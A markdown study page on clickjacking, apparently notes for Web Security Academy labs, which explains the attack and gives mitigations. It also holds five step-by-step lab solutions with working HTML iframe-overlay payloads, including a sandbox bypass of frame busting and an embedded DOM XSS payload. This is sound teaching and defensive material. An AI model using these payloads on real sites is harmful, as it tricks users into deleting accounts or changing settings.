[Home](../README.md) / [All topics](README.md) / Browser attacks

# Clickjacking

| At a glance | |
|---|---|
| **What it means** | You think you are clicking one thing, but you are clicking something hidden. |
| **What can go wrong** | Accounts deleted or settings changed by the victim's own click. |
| **Best fix** | Send `Content-Security-Policy: frame-ancestors 'none'`. |
| **Practice** | 5 labs, step by step |

**Go to:** [What it is](#what-it-is) · [Impact](#impact) · [Labs](#labs) · [Clickbandit](#clickbandit) · [Mitigation](#mitigation)

## What it is

The attacker loads a real site in an invisible frame and places it over a decoy page. The victim clicks "Win a prize" but really presses a button on the hidden site.

**Difference from CSRF:** clickjacking needs the victim to click. CSRF sends a complete request without that click.

## Impact

- Accounts deleted or settings changed by the victim's own click.
- Unwanted purchases, likes, follows or permissions.
- Forms submitted with the attacker's values.
- It works even when the site uses CSRF tokens, because the real page sends the request.

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Basic clickjacking with CSRF token protection</b></summary>

**Goal:** Make the victim delete their account.

**Method:** Place the real page, almost invisible, over a decoy.

**Steps**

1. Log in and find the **Delete account** button.
2. Put this on the exploit server:

```html
<style>
iframe { position:relative; width:1500px; height:700px; opacity:0.1; z-index:2; }
div { position:absolute; top:535px; left:220px; z-index:1; }
</style>
<div>CLICK ME</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

3. Adjust `top` and `left` until "CLICK ME" sits under the button.
4. Lower the opacity to hide the frame, then deliver it.

</details>

<details>
<summary><b>Lab 2: Prefilled form</b></summary>

**Goal:** Change the victim's email address with one click.

**Method:** The form accepts a value from the URL, so you fill it in and the victim only clicks **Update email**.

**Steps**

1. Use the basic template with `top:490px`.
2. Change the frame to:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

3. Align the button and deliver it.

</details>

<details>
<summary><b>Lab 3: Frame busting script</b></summary>

**Goal:** Do the same although the page refuses to be framed.

**Method:** The page's script tries to break out of the frame. The `sandbox` attribute stops the script but still allows the form.

**Steps**

1. Try the previous lab's page. The site breaks out of the frame.
2. Add `sandbox="allow-forms"`. Without `allow-top-navigation`, it can't escape:

```html
<iframe sandbox="allow-forms" src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

3. Align the button and deliver it.

These scripts may check that the page is the top window, make frames visible, block clicks on invisible frames or warn the user.

</details>

<details>
<summary><b>Lab 4: Combined with DOM XSS</b></summary>

**Goal:** Call `print()` with the victim's click.

**Method:** The feedback form has a DOM XSS flaw in the name, and the click submits it.

**Steps**

1. Use the template with `top:815px; left:40px`.
2. Change the frame to:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/feedback?name=<img src=1 onerror=print()>&email=hacker@attacker-website.com&subject=test&message=test#feedbackResult"></iframe>
```

3. Align the button with **Submit feedback** and deliver it.

</details>

<details>
<summary><b>Lab 5: Several clicks</b></summary>

**Goal:** Delete an account that asks "Are you sure?"

**Method:** Two decoys, one for each click.

**Steps**

1. Put this on the exploit server:

```html
<style>
iframe { position:relative; width:1000px; height:900px; opacity:0.1; z-index:2; }
.firstClick, .secondClick { position:absolute; top:515px; left:50px; z-index:1; }
.secondClick { top:315px; left:210px; }
</style>
<div class="firstClick">CLICK ME FIRST</div>
<div class="secondClick">CLICK ME NEXT</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

2. Align the first with **Delete account** and the second with **Yes**.
3. Deliver it.

</details>

## Clickbandit

Burp's [Clickbandit](https://portswigger.net/burp/documentation/desktop/tools/clickbandit) records your clicks and builds the proof of concept for you.

## Mitigation

Frame busting scripts are not enough. Use response headers.

### X-Frame-Options

```http
X-Frame-Options: deny
X-Frame-Options: sameorigin
```

Choose one. An older `allow-from` option exists, but modern browsers do not support it.

### Content Security Policy

```http
Content-Security-Policy: frame-ancestors 'none';
Content-Security-Policy: frame-ancestors 'self';
Content-Security-Policy: frame-ancestors normal-website.com;
```

Choose one. `'none'` works like `deny`, and `'self'` is similar to `sameorigin`. Test the policy and use it as one of several layers.

---

Previous: [Cross-site request forgery (CSRF)](23-csrf.md) | Next: [Cross-origin resource sharing (CORS)](25-cors.md)
